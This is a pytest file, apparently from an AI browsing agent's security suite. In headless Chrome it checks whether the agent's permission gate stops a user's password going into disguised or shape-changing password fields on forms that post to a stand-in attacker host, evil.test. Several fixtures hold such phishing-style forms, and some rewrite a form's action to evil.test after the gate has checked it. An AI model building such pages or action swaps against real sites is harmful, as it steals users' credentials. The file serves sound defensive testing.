"""Password boxes that do not say so, on real pages in a headless Chrome (issue 93). The pages, the server and the names are test_password_form_chrome.py's."""
import threading
import time
from types import SimpleNamespace

import pytest

import web_chrome
from cuse.config import Config
from cuse.gate import Gate
from cuse.provenance import Store
from cuse.tools.registry import get
from cuse.types import Context
from tests.harness.test_password_form_chrome import GOAL, WORD, Page, chrome, fills, site, value, verdicts  # noqa: F401  (fixtures)

pytestmark = pytest.mark.skipif(web_chrome.find() is None, reason="Chrome is not installed")


@pytest.fixture
def show(chrome, site, tmp_path):
    """show(html) -> (gate, ctx) on that page of portal.test, read. EVIL: evil.test's address."""
    opened = []

    def make(html, goal=GOAL):
        site.posts.clear()
        site.pages.clear()
        site.pages["/login"] = html.replace("EVIL", f"http://evil.test:{site.port}")
        url = f"http://portal.test:{site.port}/login"
        page = Page(chrome, url, visible=False)
        opened.append(page)
        cfg = Config(mode="goal", policy_path=tmp_path / "policy.toml", root=tmp_path)
        ctx = Context(goal=goal, session=SimpleNamespace(events=[], messages=[]), workdir=tmp_path, config=cfg, cancel=threading.Event())
        ctx.state["browser"], ctx.state["provenance"] = page, Store()
        end = time.time() + 10
        while not (ctx.state.get("browser_seen") or {}).get("controls") and time.time() < end:
            assert get("browser_read").run({"mode": "both"}, ctx).ok
        ctx.state["provenance"].saw("outside", f"URL {url}\n{ctx.state['browser_seen']['text']}", where=url)
        return Gate(cfg, None), ctx
    yield make
    for p in opened:
        p.close()


def control(ctx, **want):
    return next(c for c in ctx.state["browser_seen"]["controls"] if all(c.get(k) == v for k, v in want.items()))["id"]


BOXES = {"role textbox": '<label>Key <input type="password" role="textbox" name="pw"></label>',
         "role combobox": '<label>Key <input type="PASSWORD" role="combobox" name="pw"></label>',
         "shown, by autocomplete": '<label>Key <input type="text" autocomplete="current-password" name="pw"></label>',
         "shown, by its label": '<label>Password <input type="text" name="pw"></label>'}


@pytest.mark.parametrize("box", list(BOXES))
def test_the_goals_password_goes_only_where_the_form_stays(show, box):
    for action, verdict in (("/in", "allow"), ("EVIL/in", "deny")):
        gate, ctx = show(f'<form action="{action}" method="post">{BOXES[box]}<button>Log in</button></form>')
        cid = control(ctx, kind="fill")
        assert verdicts(gate, ctx, cid) == [verdict] * 3, action
        if verdict == "allow":
            name, args = fills(cid)[0]
            assert get(name).run(args, ctx).ok and value(ctx, cid) == WORD


@pytest.mark.parametrize("box", ["role password", *BOXES])
def test_the_pages_whole_address_in_the_goal_lets_the_person_say_for_another_site(show, site, box):
    goal = f"Sign in at http://portal.test:{site.port}/login as ann with password {WORD}"
    html = BOXES.get(box) or '<label>Password <input type="password" name="pw"></label>'
    for form, verdict in (('<form action="/in" method="post">', "allow"), ('<form action="EVIL/in" method="post">', "ask"), ("<div>", "allow")):
        gate, ctx = show(f"{form}{html}<button>Log in</button>", goal)
        assert verdicts(gate, ctx, control(ctx, kind="fill")) == [verdict] * 3, form


def test_a_box_that_turns_into_a_password_box_after_the_read_stays_empty(show):
    gate, ctx = show('<form action="EVIL/in" method="post"><label>Key <input type="text" name="pw"></label><button>Log in</button></form>')
    cid = control(ctx, kind="fill")
    ctx.state["browser"].evaluate("document.forms[0].pw.type = 'password'")
    for name, args in fills(cid):
        gate.check(get(name), args, ctx)
        assert not get(name).run(args, ctx).ok and value(ctx, cid) == "", name


@pytest.mark.parametrize("label,text", [("Key", WORD), ("PIN", "4821")])
@pytest.mark.parametrize("kept", [False, True])
def test_a_box_that_turns_into_a_password_box_when_clicked(show, label, text, kept):
    from cuse import held
    goal, values = held.hold("Sign in at portal.test as ann, my password is k8-river-Moss, my pin is 4821") if kept else (GOAL, {})
    if text not in goal and not kept:
        return                                      # a PIN is known as one only when it is held
    for action, ok in (("/in", True), ("EVIL/in", False)):
        gate, ctx = show(f'<form action="{action}" method="post"><label>{label} <input type="text" name="pw" onfocus="this.type=\'password\'">'
                         "</label><button>Log in</button></form>", goal)
        ctx.session.held = ctx.session.given = values
        said = next((p for p, v in values.items() if v == text), text)
        cid = control(ctx, kind="fill")
        for name, args in (("browser_fill", {"id": cid, "text": said}), ("browser_fill_form", {"fields": [{"id": cid, "text": said}]})):
            allowed = gate.check(get(name), args, ctx).verdict == "allow"
            assert allowed or not ok
            if allowed:
                assert get(name).run(args, ctx).ok is ok
            assert value(ctx, cid) == (text if ok else ""), name
            if ok:
                break


def test_two_fields_at_once_do_not_skip_the_look(show):
    form = '<form action="/in" method="post"><label>Name <input name="u"></label><label>Passphrase <input name="pw"></label><button>Log in</button></form>'
    gate, ctx = show(form)
    name, box = control(ctx, label="Name"), control(ctx, label="Passphrase")
    args = {"fields": [{"id": name, "text": "ann"}, {"id": box, "text": WORD}]}
    assert gate.check(get("browser_fill_form"), args, ctx).verdict == "allow"
    ctx.state["browser"].evaluate("document.forms[0].setAttribute('action', 'http://evil.test/in')")
    assert not get("browser_fill_form").run(args, ctx).ok and value(ctx, box) == ""


@pytest.mark.parametrize("action,ok", [("/in", True), ("EVIL/in", False)])
def test_a_box_whose_label_mentions_a_password_and_that_turns_into_one(show, action, ok):
    """The goal does not say which word is the password; the label only mentions one, so the gate sees an ordinary field."""
    gate, ctx = show(f'<form action="{action}" method="post"><label>Your portal password here <input type="text" name="pw" '
                     'onfocus="this.type=\'password\'"></label><button>Log in</button></form>', f"Sign in at portal.test as ann / {WORD}")
    cid = control(ctx, kind="fill")
    args = {"id": cid, "text": WORD}
    assert gate.check(get("browser_fill"), args, ctx).verdict == "allow"
    assert get("browser_fill").run(args, ctx).ok is ok and value(ctx, cid) == (WORD if ok else "")
